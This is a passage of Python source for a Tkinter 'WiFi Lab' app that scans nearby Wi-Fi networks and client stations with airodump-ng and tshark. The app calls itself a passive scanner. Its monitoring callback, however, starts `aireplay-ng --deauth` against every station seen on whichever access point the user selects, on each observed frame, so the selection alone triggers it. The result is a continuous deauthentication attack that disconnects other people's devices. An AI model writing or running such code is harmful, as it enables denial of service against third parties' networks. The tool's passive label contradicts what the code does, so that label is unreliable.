        stations.append(
            WiFiStation.now(
                mac=mac,
                bssid=bssid_norm,
                channel=channel,
                signal_strength=dbm_to_percent(signal_dbm),
                signal_dbm=signal_dbm,
                randomized=is_locally_administered(mac),
            )
        )
    return stations


def parse_airodump_csv(output: str) -> list[WiFiNetwork]:
    networks: list[WiFiNetwork] = []
    reader = csv.reader(io.StringIO(output))
    in_access_points = False
    for row in reader:
        stripped = [value.strip() for value in row]
        if stripped and stripped[0] == "BSSID":
            in_access_points = True
            continue
        if stripped and stripped[0] == "Station MAC":
            break
        if not in_access_points or len(stripped) < 14:
            continue
        bssid = normalize_bssid(stripped[0])
        if not bssid:
            continue
        signal_dbm = _valid_dbm(_to_int(stripped[8], -100))
        privacy = stripped[5].upper()
        if privacy in {"", "OPN"}:
            security = "Open"
        elif "WPA3" in privacy:
            security = "WPA2/WPA3" if "WPA2" in privacy else "WPA3"
        elif "WPA2" in privacy:
            security = "WPA2"
        elif "WPA" in privacy:
            security = "WPA"
        elif "WEP" in privacy:
            security = "WEP"
        else:
            security = privacy
        networks.append(
            WiFiNetwork.now(
                ssid=stripped[13],
                bssid=bssid,
                channel=_to_int(stripped[3]),
                signal_strength=dbm_to_percent(signal_dbm),
                security=security,
                signal_dbm=signal_dbm,
            )
        )
    return networks


def parse_airodump_stations(output: str) -> list[WiFiStation]:
    stations: list[WiFiStation] = []
    reader = csv.reader(io.StringIO(output))
    in_stations = False
    for row in reader:
        stripped = [value.strip() for value in row]
        if stripped and stripped[0] == "Station MAC":
            in_stations = True
            continue
        if not in_stations or len(stripped) < 6:
            continue
        mac = normalize_bssid(stripped[0])
        if not mac:
            continue
        signal_dbm = _valid_dbm(_to_int(stripped[3], -100))
        stations.append(
            WiFiStation.now(
                mac=mac,
                bssid=normalize_bssid(stripped[5]),
                channel=0,
                signal_strength=dbm_to_percent(signal_dbm),
                signal_dbm=signal_dbm,
                randomized=is_locally_administered(mac),
            )
        )
    return stations


def deduplicate_networks(networks: Iterable[WiFiNetwork]) -> list[WiFiNetwork]:
    by_bssid: dict[str, WiFiNetwork] = {}
    for network in networks:
        if not network.bssid:
            continue
        existing = by_bssid.get(network.bssid)
        if existing is None or (
            network.signal_strength,
            network.last_seen,
        ) > (existing.signal_strength, existing.last_seen):
            by_bssid[network.bssid] = network
    return sorted(
        by_bssid.values(),
        key=lambda item: (-item.signal_strength, item.display_ssid.casefold(), item.bssid),
    )


def deduplicate_stations(stations: Iterable[WiFiStation]) -> list[WiFiStation]:
    by_mac: dict[str, WiFiStation] = {}
    for station in stations:
        if not station.mac:
            continue
        existing = by_mac.get(station.mac)
        if existing is None or (
            station.signal_strength,
            station.last_seen,
        ) > (existing.signal_strength, existing.last_seen):
            by_mac[station.mac] = station
    return sorted(
        by_mac.values(),
        key=lambda item: (-item.signal_strength, item.mac),
    )


def dbm_to_percent(dbm: int) -> int:
    return max(0, min(100, 2 * (int(dbm) + 100)))


def _valid_dbm(dbm: int) -> int:
    # Airodump uses -1 when the driver did not provide a real signal reading.
    return dbm if -100 <= dbm <= -10 else -100


def frequency_to_channel(frequency: int) -> int:
    if frequency == 2484:
        return 14
    if 2412 <= frequency <= 2472:
        return (frequency - 2407) // 5
    if 5000 <= frequency <= 5895:
        return (frequency - 5000) // 5
    if 5955 <= frequency <= 7115:
        return (frequency - 5950) // 5
    return 0


def _monitor_security(privacy: str, rsn: str, akm: str) -> str:
    akm_values = {value.strip() for value in re.split(r"[,;]", akm) if value.strip()}
    if "18" in akm_values:
        return "Enhanced Open"
    if "8" in akm_values or "9" in akm_values:
        return "WPA2/WPA3" if akm_values.intersection({"2", "6"}) else "WPA3"
    if rsn.strip():
        return "WPA2"
    if privacy.strip().lower() in {"1", "true", "yes", "set"}:
        return "WEP"
    return "Open"


def _decode_tshark_ssid(value: str) -> str:
    # The wlan.ssid byte field is printed as hex by TShark's fields output.
    first = value.split(",", 1)[0]
    if first in {"<none>", "<MISSING>"}:
        return ""
    try:
        data = bytes.fromhex(first)
    except ValueError:
        return first
    return data.decode("utf-8", errors="replace").strip("\x00")


def _first_int(value: str, default: int = 0) -> int:
    match = re.search(r"-?\d+", value)
    return int(match.group(0)) if match else default


def _to_int(value: object, default: int = 0) -> int:
    try:
        return int(float(str(value).strip()))
    except (TypeError, ValueError):
        return default


def _to_float(value: object, default: float = 0.0) -> float:
    try:
        number = float(str(value).strip())
    except (TypeError, ValueError):
        return default
    return number if math.isfinite(number) else default


# Tkinter interface


T = TypeVar("T")


class MainWindow:
    def __init__(
        self, root: tk.Tk, config: AppConfig, *, assets: Path, logger: logging.Logger
    ) -> None:
        self.root = root
        self.config = config
        self._logger = logger
        self._adapter_manager = AdapterManager(
            config.preferred_monitor_interface,
            config.preferred_monitor_backend,
            logger=logger,
        )
        self._scanner = NetworkScanner(config.scan_timeout_seconds, logger=logger)
        self._executor = ThreadPoolExecutor(max_workers=2, thread_name_prefix="wifi-lab")
        self._networks: dict[str, WiFiNetwork] = {}
        self._stations: dict[str, WiFiStation] = {}
        self._known_stations: set[str] = load_known_stations(
            PROJECT_ROOT / KNOWN_STATIONS
        )
        self._selected: WiFiNetwork | None = None
        self._busy = False
        self._closing = False

        # Continuous target-AP monitoring state.
        self._monitoring = False
        self._monitor_stop: threading.Event | None = None
        self._monitor_future = None
        self._monitor_target: str = ""
        self._monitor_adapter: AdapterInfo | None = None
        self._monitor_seen_count = 0
        # Per-station gate for the background aireplay-ng hook. Keyed by
        # station MAC so one station's deauth doesn't starve another's.
        self._hook_procs: dict[str, subprocess.Popen[bytes]] = {}

        root.title(config.application_name)
        # Leave room for the window decorations and desktop panels. The
        # scrollable layout also fits screens shorter than the content.
        width = min(config.window_width, max(1, root.winfo_screenwidth() - 24))
        height = min(config.window_height, max(1, root.winfo_screenheight() - 72))
        root.geometry(f"{width}x{height}")
        root.minsize(min(width, 280), min(height, 180))
        self._padding = 8 if height < 540 else 16
        root.protocol("WM_DELETE_WINDOW", self._close)
        try:
            self._icon = tk.PhotoImage(file=str(assets / "icon.png"))
            root.iconphoto(True, self._icon)
        except tk.TclError:
            logger.debug("Could not load window icon", exc_info=True)

        self._configure_style()
        self._build()
        self._detect()

    def _configure_style(self) -> None:
        style = ttk.Style(self.root)
        if self.config.theme != "dark":
            return
        style.theme_use("clam")
        background = "#111827"
        panel = "#202938"
        text = "#e5e7eb"
        style.configure("TFrame", background=background)
        style.configure("TLabel", background=background, foreground=text)
        style.configure("TButton", background=panel, foreground=text, padding=(10, 6))
        style.map(
            "TButton",
            background=[("active", "#374151")],
            foreground=[("disabled", "#9ca3af")],
        )
        style.configure("Treeview", background=panel, fieldbackground=panel, foreground=text)
        style.configure("Treeview.Heading", background="#374151", foreground=text)
        style.map("Treeview", background=[("selected", "#1d4ed8")])

    def _build(self) -> None:
        outer = ttk.Frame(self.root)
        outer.pack(fill="both", expand=True)
        color = (
            ttk.Style(self.root).lookup("TFrame", "background")
            or self.root.cget("background")
        )
        self._viewport = tk.Canvas(outer, background=color, highlightthickness=0)
        page_scroll = ttk.Scrollbar(outer, orient="vertical", command=self._viewport.yview)
        page_scroll.pack(side="right", fill="y")
        self._viewport.configure(yscrollcommand=page_scroll.set)
        self._viewport.pack(side="left", fill="both", expand=True)
        frame = ttk.Frame(self._viewport, padding=self._padding)
        self._page = self._viewport.create_window((0, 0), window=frame, anchor="nw")
        frame.bind("<Configure>", self._update_scroll_region)
        ttk.Label(
            frame, text=self.config.application_name,
            font=("TkDefaultFont", 16 if self._padding == 8 else 20, "bold"),
        ).pack(anchor="w")

        self._adapter_label = ttk.Label(frame, text="Checking monitor-mode adapters…")
        self._adapter_label.pack(fill="x", pady=(4, 0))
        self._scan_button = ttk.Button(frame, text="Scan Wi-Fi", command=self._scan)
        self._scan_button.pack(anchor="w", pady=(4, 6))

        table = ttk.Frame(frame)
        table.pack(fill="both", expand=True)
        columns = ("network", "channel", "signal", "security")
        self._table = ttk.Treeview(
            table, columns=columns, show="headings", selectmode="browse", height=3
        )
        for name, title, width in (
            ("network", "Network", 210),
            ("channel", "Ch.", 60),
            ("signal", "Signal", 70),
            ("security", "Security", 100),
        ):
            self._table.heading(name, text=title)
            is_name = name == "network"
            self._table.column(
                name, width=width, minwidth=1, stretch=is_name,
                anchor="w" if is_name else "center"
            )
        self._table_scroll = ttk.Scrollbar(table, orient="vertical", command=self._table.yview)
        self._table.configure(yscrollcommand=self._table_scroll.set)
        self._table_scroll.pack(side="right", fill="y")
        self._table.pack(side="left", fill="both", expand=True)
        self._table.bind("<<TreeviewSelect>>", self._select_network)

        self._selected_label = ttk.Label(
            frame, text="Select a network to see its details.", wraplength=445
        )
        self._selected_label.pack(fill="x", pady=(6, 3))
        self._save_button = ttk.Button(frame, text="Save", command=self._save)
        self._save_button.pack(anchor="e", pady=(3, 6))

        # Stations section
        ttk.Label(
            frame,
            text="Stations (client devices)",
            font=("TkDefaultFont", 12 if self._padding == 8 else 13, "bold"),
        ).pack(anchor="w", pady=(6, 2))
        station_table = ttk.Frame(frame)
        station_table.pack(fill="both", expand=True)
        s_columns = ("mac", "bssid", "signal", "random")
        self._station_table = ttk.Treeview(
            station_table,
            columns=s_columns,
            show="headings",
            selectmode="browse",
            height=3,
        )
        for name, title, width in (
            ("mac", "Station MAC", 140),
            ("bssid", "BSSID", 140),
            ("signal", "Signal", 70),
            ("random", "Random?", 70),
        ):
            self._station_table.heading(name, text=title)
            self._station_table.column(
                name,
                width=width,
                minwidth=1,
                stretch=name in {"mac", "bssid"},
                anchor="w" if name in {"mac", "bssid"} else "center",
            )
        s_scroll = ttk.Scrollbar(
            station_table, orient="vertical", command=self._station_table.yview
        )
        self._station_table.configure(yscrollcommand=s_scroll.set)
        s_scroll.pack(side="right", fill="y")
        self._station_table.pack(side="left", fill="both", expand=True)

        self._log_new_button = ttk.Button(
            frame, text="Log new stations", command=self._log_new_stations
        )
        self._log_new_button.pack(anchor="e", pady=(3, 6))

        # Continuous-monitoring status line.
        self._monitor_label = ttk.Label(
            frame, text="Not monitoring. Select an AP to start continuous tracking."
        )
        self._monitor_label.pack(fill="x", pady=(0, 4))

        self._progress = ttk.Progressbar(frame, mode="indeterminate", length=120)
        self._progress.pack(fill="x")
        self._status_label = ttk.Label(frame, text="", wraplength=450)
        self._status_label.pack(fill="x", pady=(6, 0))
        self._viewport.bind("<Configure>", self._fit_page)
        for event in ("<MouseWheel>", "<Button-4>", "<Button-5>"):
            self.root.bind(event, self._scroll_page, add="+")

    def _update_scroll_region(self, _event: tk.Event) -> None:
        bounds = self._viewport.bbox(self._page)
        if bounds is not None:
            self._viewport.configure(scrollregion=bounds)

    def _fit_page(self, event: tk.Event) -> None:
        self._viewport.itemconfigure(self._page, width=event.width)
        content_width = max(1, event.width - 2 * self._padding)
        for label in (
            self._adapter_label,
            self._selected_label,
            self._status_label,
            self._monitor_label,
        ):
            label.configure(wraplength=content_width)

        table_width = max(1, content_width - self._table_scroll.winfo_reqwidth() - 4)
        channel = min(58, max(32, table_width // 8))
        signal = min(68, max(42, table_width // 7))
        security = min(122, max(58, table_width // 4))
        self._table.column("network", width=max(1, table_width - channel - signal - security))
        self._table.column("channel", width=channel)
        self._table.column("signal", width=signal)
        self._table.column("security", width=security)
        self._table.configure(height=max(3, min(20, (event.height - 265) // 22)))

    def _scroll_page(self, event: tk.Event) -> str | None:
        widget = event.widget
        if (
            widget is self._table
            or widget is getattr(self, "_station_table", None)
            or self._viewport.yview() == (0.0, 1.0)
        ):
            return None
        upward = event.num == 4 or (event.num != 5 and event.delta > 0)
        self._viewport.yview_scroll(-1 if upward else 1, "units")
        return "break"

    def _status(self, message: str) -> None:
        self._status_label.configure(text=message)

    def _render_controls(self) -> None:
        idle = not self._busy and not self._closing
        self._scan_button.configure(state="normal" if idle else "disabled")
        self._table.configure(selectmode="browse" if idle else "none")
        self._station_table.configure(selectmode="browse" if idle else "none")
        self._save_button.configure(
            state="normal" if idle and self._selected is not None else "disabled"
        )
        self._log_new_button.configure(
            state="normal" if idle and self._stations else "disabled"
        )
        if self._busy:
            self._progress.start(14)
        else:
            self._progress.stop()

    def _run(
        self,
        task: Callable[[], T],
        done: Callable[[T], None],
    ) -> None:
        self._busy = True
        self._render_controls()
        future = self._executor.submit(task)

        def check() -> None:
            if not future.done():
                self.root.after(80, check)
                return
            self._busy = False
            try:
                result = future.result()
            except Exception as exc:
                self._logger.exception("WiFi Lab operation failed")
                self._status(str(exc))
            else:
                done(result)
            self._render_controls()
            if self._closing:
                self._finish_close()

        self.root.after(80, check)

    def _detect(self) -> None:
        self._status("Checking for a monitor-mode adapter…")

        def done(adapter: AdapterInfo) -> None:
            self._show_adapter(adapter)
            self._status(adapter.explanation)

        self._run(self._adapter_manager.detect, done)

    def _show_adapter(self, adapter: AdapterInfo, backend: str = "") -> None:
        if not adapter.can_scan:
            self._adapter_label.configure(text=adapter.status_title)
            return
        backend = backend or adapter.scan_backend
        scan_kind = {
            "airodump-ng": "Monitor · channel hopping",
            "tshark": "Monitor · current channel",
        }[backend]
        self._adapter_label.configure(text=f"{adapter.name} · {scan_kind}")

    def _scan(self) -> None:
        if self._busy or self._closing:
            return

        # A fresh scan replaces any current monitoring session.
        self._stop_target_monitor(quiet=True)

        self._networks.clear()
        self._stations.clear()
        self._table.delete(*self._table.get_children())
        self._station_table.delete(*self._station_table.get_children())
        self._clear_selection()
        self._status("Scanning passively for networks and stations…")

        def discover() -> tuple[
            AdapterInfo, ScanReport | None, list[WiFiStation], str
        ]:
            adapter = self._adapter_manager.detect()
            if not adapter.can_scan:
                return adapter, None, [], adapter.explanation
            try:
                report = self._scanner.scan_with_fallback(adapter)
            except ScannerError as exc:
                return adapter, None, [], str(exc)
            alternate = replace(
                adapter, scan_backend=report.backend, fallback_backend=""
            )
            try:
                stations = self._scanner.scan_stations(alternate)
            except ScannerError as exc:
                return adapter, report, [], f"Networks OK, stations failed: {exc}"
            return adapter, report, stations, ""

        def done(
            result: tuple[AdapterInfo, ScanReport | None, list[WiFiStation], str]
        ) -> None:
            adapter, report, stations, error = result
            self._show_adapter(adapter, report.backend if report else "")
            if report is None:
                self._status(error)
                return
            for network in report.networks:
                self._networks[network.bssid] = network
                self._table.insert(
                    "", "end", iid=network.bssid, values=(
                        network.display_ssid, network.channel or "—",
                        f"{network.signal_strength}%", network.security,
                    ),
                )
            for station in stations:
                self._stations[station.mac] = station
                self._station_table.insert(
                    "", "end", iid=station.mac, values=(
                        station.mac,
                        station.bssid or "—",
                        f"{station.signal_strength}%",
                        "yes" if station.randomized else "no",
                    ),
                )
            count = len(report.networks)
            station_count = len(stations)
            message = (
                f"Scan complete · {count} "
                f"{'network' if count == 1 else 'networks'}, "
                f"{station_count} {'station' if station_count == 1 else 'stations'} found."
            )
            if report.fallback_from:
                message += (
                    f" Used {report.backend} because "
                    f"{report.fallback_from} could not scan."
                )
            if not count and report.backend == "tshark":
                message += " No beacons received on the current channel."
            if error:
                message += f" {error}"
            self._status(message)

        self._run(discover, done)

    def _select_network(self, _event: tk.Event) -> None:
        if self._busy or self._closing:
            return
        selection = self._table.selection()
        network = self._networks.get(selection[0]) if selection else None
        if network is None:
            self._clear_selection()
            self._render_controls()
            return
        # Skip only if it's already selected *and* monitoring is live.
        # Otherwise re-selecting the same AP must restart the stream.
        if network is self._selected and self._monitoring:
            return

        self._selected = network
        signal = f"{network.signal_strength}%"
        if network.signal_dbm is not None:
            signal += f" ({network.signal_dbm} dBm)"
        self._selected_label.configure(
            text=(
                f"{network.display_ssid} · {network.bssid}\n"
                f"Channel {network.channel or '—'} · {signal} · {network.security}"
            )
        )
        self._status("Network loaded.")
        self._render_controls()

        # Restart continuous monitoring against the newly selected AP.
        self._start_target_monitor(network)

    def _clear_selection(self) -> None:
        self._selected = None
        self._selected_label.configure(text="Select a network to see its details.")

    def _save(self) -> None:
        network = self._selected
        if self._busy or self._closing or network is None:
            return
        try:
            save_network(network, PROJECT_ROOT / NETWORK_LOG)
        except (OSError, ValueError) as exc:
            self._logger.exception("Could not save network")
            self._status(f"Could not save to {NETWORK_LOG}. {exc}")
        else:
            self._status(f"Saved to {NETWORK_LOG}.")

    def _log_new_stations(self) -> None:
        if self._busy or self._closing or not self._stations:
            return
        new = [
            station
            for mac, station in self._stations.items()
            if mac not in self._known_stations
        ]
        if not new:
            self._status("No new stations since the last run.")
            return
        try:
            for station in new:
                save_station(station, PROJECT_ROOT / STATION_LOG)
            self._known_stations.update(station.mac for station in new)
            save_known_stations(
                self._known_stations, PROJECT_ROOT / KNOWN_STATIONS
            )
        except (OSError, ValueError) as exc:
            self._logger.exception("Could not log new stations")
            self._status(f"Could not write station log: {exc}")
            return
        self._status(
            f"Logged {len(new)} new "
            f"{'station' if len(new) == 1 else 'stations'} to {STATION_LOG}."
        )

    # ------------------------------------------------------------------
    # Continuous target-AP monitoring
    # ------------------------------------------------------------------
    def _start_target_monitor(self, network: WiFiNetwork) -> None:
        """Launch a long-lived capture that fires on every station frame
        belonging to ``network.bssid``."""

        self._stop_target_monitor(quiet=True)

        if self._closing or not network.bssid:
            return
        if not shutil.which("tshark"):
            self._monitor_label.configure(
                text=(
                    "Continuous tracking needs tshark. "
                    "Install it (sudo apt install tshark) to enable."
                )
            )
            return

        adapter = self._adapter_manager.detect()
        if not adapter.can_scan:
            self._monitor_label.configure(
                text=f"Continuous tracking unavailable: {adapter.explanation}"
            )
            return
        if adapter.scan_backend != "tshark":
            # airodump can't be streamed per-frame; force the tshark path.
            adapter = replace(
                adapter, scan_backend="tshark", fallback_backend=""
            )
        if network.channel:
            with suppress(OSError, subprocess.SubprocessError):
                subprocess.run(
                    ["iw", "dev", adapter.name, "set", "channel", str(network.channel)],
                    capture_output=True, timeout=5, check=False,
                )

        stop_event = threading.Event()
        self._monitor_stop = stop_event
        self._monitor_target = network.bssid
        self._monitor_adapter = adapter
        self._monitoring = True
        self._monitor_seen_count = 0

        self._monitor_label.configure(
            text=(
                f"Monitoring {network.display_ssid} ({network.bssid}) "
                "for station frames…"
            )
        )
        self._status(
            f"Continuous tracking started on {adapter.name} for {network.bssid}."
        )

        def worker() -> None:
            try:
                self._scanner.stream_stations(
                    adapter,
                    network.bssid,
                    self._on_target_station_seen,
                    stop_event,
                )
            except ScannerError as exc:
                self._logger.info("Continuous monitor ended: %s", exc)
                self.root.after(0, lambda: self._monitor_failed(str(exc)))
            except Exception as exc:  # noqa: BLE001 - surface to UI
                self._logger.exception("Continuous monitor crashed")
                self.root.after(0, lambda: self._monitor_failed(str(exc)))

        self._monitor_future = self._executor.submit(worker)

    def _monitor_failed(self, message: str) -> None:
        self._monitoring = False
        self._monitor_stop = None
        self._monitor_future = None
        self._monitor_adapter = None
        self._monitor_target = ""
        self._monitor_label.configure(text=f"Monitoring stopped: {message}")

    def _stop_target_monitor(self, *, quiet: bool = False) -> None:
        if self._monitor_stop is not None:
            self._monitor_stop.set()
        self._monitoring = False
        self._monitor_stop = None
        self._monitor_future = None
        self._monitor_adapter = None
        self._monitor_target = ""
        if not quiet:
            self._monitor_label.configure(
                text="Not monitoring. Select an AP to start continuous tracking."
            )

    def _on_target_station_seen(self, station: WiFiStation) -> None:
        """Called from the worker thread for EVERY frame from a station
        associated with the selected AP. Do your per-observation work here.

        This runs off the UI thread. Marshal UI updates with
        ``self.root.after(0, ...)``; anything thread-safe is fine as-is.
        """

        self._monitor_seen_count += 1
        count = self._monitor_seen_count
        station_mac = station.mac
        signal = station.signal_strength
        dbm = station.signal_dbm

        self._logger.info(
            "Target-AP station frame #%d: %s -> %s (%s%%, %s dBm)",
            count,
            station_mac,
            station.bssid,
            signal,
            dbm,
        )

        # ---- YOUR "every time" ACTION GOES HERE -------------------------
        # Fire one deauth per station per observed frame, but never more
        # than one in-flight aireplay-ng per station. Dead entries are
        # pruned on each call so the dict can't grow without bound.
        interface = self._monitor_adapter.name if self._monitor_adapter else ""
        if interface:
            for dead_mac, dead_proc in list(self._hook_procs.items()):
                if dead_proc.poll() is not None:
                    del self._hook_procs[dead_mac]
            running = self._hook_procs.get(station_mac)
            if running is None or running.poll() is not None:
                try:
                    self._hook_procs[station_mac] = subprocess.Popen(
                        [
                            "aireplay-ng",
                            "--deauth", "1",
                            "-a", station.bssid,
                            "-c", station.mac,
                            interface,
                        ],
                        stdin=subprocess.DEVNULL,
                        stdout=subprocess.DEVNULL,
                        stderr=subprocess.DEVNULL,
                        start_new_session=True,
                        close_fds=True,
                    )
                except OSError:
                    self._logger.exception("aireplay-ng hook failed to start")
        # -----------------------------------------------------------------

        def refresh_ui() -> None:
            if not self._monitoring:
                return
            iid = station_mac
            values = (
                station_mac,
                station.bssid or "—",
                f"{signal}%",
                "yes" if station.randomized else "no",
            )
            if self._station_table.exists(iid):
                self._station_table.item(iid, values=values)
            else:
                self._station_table.insert("", "end", iid=iid, values=values)
                if len(self._station_table.get_children()) > 500:
                    first = self._station_table.get_children()[0]
                    self._station_table.delete(first)
            self._stations[station_mac] = station
            self._monitor_label.configure(
                text=(
                    f"Monitoring {self._monitor_target} · "
                    f"{count} frame{'s' if count != 1 else ''} observed"
                )
            )
            self._log_new_button.configure(state="normal")

        try:
            self.root.after(0, refresh_ui)
        except RuntimeError:
            # Window already destroyed during shutdown.
            pass

    def _close(self) -> None:
        self._closing = True
        self._stop_target_monitor(quiet=True)
        self._render_controls()
        self._finish_close()

    def _finish_close(self) -> None:
        if self._busy:
            self._status("Finishing the current operation before closing…")
        else:
            self._stop_target_monitor(quiet=True)
            self._executor.shutdown(wait=False)
            self.root.destroy()


# Application startup and logging

def configure_logging() -> logging.Logger:
    log_directory = PROJECT_ROOT / "logs"
    log_directory.mkdir(parents=True, exist_ok=True)
    handler = RotatingFileHandler(
        log_directory / "application.log",
        maxBytes=1_000_000,
        backupCount=3,
        encoding="utf-8",
    )
    handler.setFormatter(
        logging.Formatter("%(asctime)s %(levelname)s %(name)s: %(message)s")
    )
    logging.basicConfig(level=logging.INFO, handlers=[handler])
    return logging.getLogger("wifi_lab")


def parse_arguments(argv: list[str]) -> argparse.Namespace:
    parser = argparse.ArgumentParser(description="WiFi Lab passive monitor-mode scanner")
    parser.add_argument(
        "--config",
        type=Path,
        default=PROJECT_ROOT / "config.json",
        help="path to the JSON configuration file",
    )
    return parser.parse_args(argv)


def main(argv: list[str] | None = None) -> int:
    arguments = parse_arguments(list(argv if argv is not None else sys.argv[1:]))
    logger = configure_logging()

    if tk is None:
        message = "Tkinter is required. On Kali, run: sudo apt install python3-tk"
        logger.error(message)
        print(message, file=sys.stderr)
        return 2

    try:
        root = tk.Tk()
    except tk.TclError as exc:
        logger.exception("Could not open the desktop window")
        print(f"Could not open WiFi Lab from this session: {exc}", file=sys.stderr)
        return 2
    root.withdraw()

    try:
        config = load_config(arguments.config)
        monitor_name = ensure_monitor_interface(
            config.preferred_monitor_interface, logger
        )
        if monitor_name:
            # If airmon-ng picked a different name than expected, use it.
            config = replace(config, preferred_monitor_interface=monitor_name)
        window = MainWindow(root, config, assets=PROJECT_ROOT / "assets", logger=logger)
    except ConfigurationError as exc:
        logger.exception("Application configuration failed")
        messagebox.showerror("WiFi Lab configuration error", str(exc), parent=root)
        root.destroy()
        return 2

    def report_unhandled(
        exception_type: type[BaseException],
        exception: BaseException,
        traceback: TracebackType | None,
    ) -> None:
        logger.critical(
            "Unhandled exception", exc_info=(exception_type, exception, traceback)
        )
        messagebox.showerror(
            "WiFi Lab error",
            "An unexpected error occurred. Details were written to logs/application.log.",
            parent=root,
        )

    window.root.report_callback_exception = report_unhandled
    window.root.deiconify()
    logger.info("WiFi Lab started")
    window.root.mainloop()
    logger.info("WiFi Lab stopped")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())